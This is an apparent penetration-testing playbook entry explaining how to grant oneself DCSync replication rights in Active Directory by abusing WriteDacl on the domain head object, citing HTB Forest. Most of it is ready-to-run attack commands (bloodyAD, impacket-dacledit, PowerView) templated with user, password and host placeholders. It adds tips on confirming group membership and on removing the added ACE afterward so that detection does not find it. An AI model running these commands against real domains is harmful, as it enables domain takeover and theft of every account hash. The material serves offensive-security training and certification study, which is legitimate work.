---
id: dcsync-rights-writedacl
title: Grant yourself DCSync via WriteDacl (add a replication ACE to the domain head)
section: Active Directory — attack paths
phase: Privilege Escalation
attack:
  tactic: TA0004
  techniques: [T1098]
platform: [windows, network]
certs: [oscp, cpts, crtp, crto]
source: MITRE ATT&CK T1098; BloodHound DCSync edge; HTB Forest (Account Operators → Exchange Windows Permissions → WriteDacl → DCSync)
pair: dcsync-rights-5136
---

The DCSync *dump* (`dcsync-secretsdump`) assumes you already hold the replication rights.
This is how you **earn** them: with `WriteDacl`/`WriteOwner` over the domain head object,
write a new ACE granting a principal you control the two extended rights
**DS-Replication-Get-Changes** (`1131f6aa-…`) and **DS-Replication-Get-Changes-All**
(`1131f6ad-…`). That principal can now DCSync — no DA, no reset. The WriteDacl is often
inherited through a group: on HTB Forest it came from **Exchange Windows Permissions**, so
the step before this one is adding your account to that group (`net rpc group addmem …`
fails loudly — prefer it over `bloodyAD add groupMember`, whose success print is not
write-confirmed; verify the group's `member` attribute actually changed). `<principal>` is
the account you want to grant; `<domain-dn>` is the domain head (`DC=htb,DC=local`).

```sh
# Remote — bloodyAD figures the domain head from -d; grants both replication rights:
bloodyAD -u {{user}} -p {{password}} -d {{domain}} --host {{rhost}} add dcsync <principal>

# Remote — impacket writes the ACE on the domain object directly:
impacket-dacledit -action write -rights DCSync -principal <principal> -target-dn '<domain-dn>' -dc-ip {{rhost}} {{domain}}/{{user}}:{{password}}

# On-host — PowerView equivalent:
# Add-DomainObjectAcl -TargetIdentity '<domain-dn>' -PrincipalIdentity <principal> -Rights DCSync
```

Rights in hand, run `dcsync-secretsdump` to replicate the hashes. Clean up the ACE
afterwards (`bloodyAD … remove dcsync <principal>` / `dacledit -action remove`) — a
dangling self-grant on the domain DACL is exactly what the paired detection hunts.
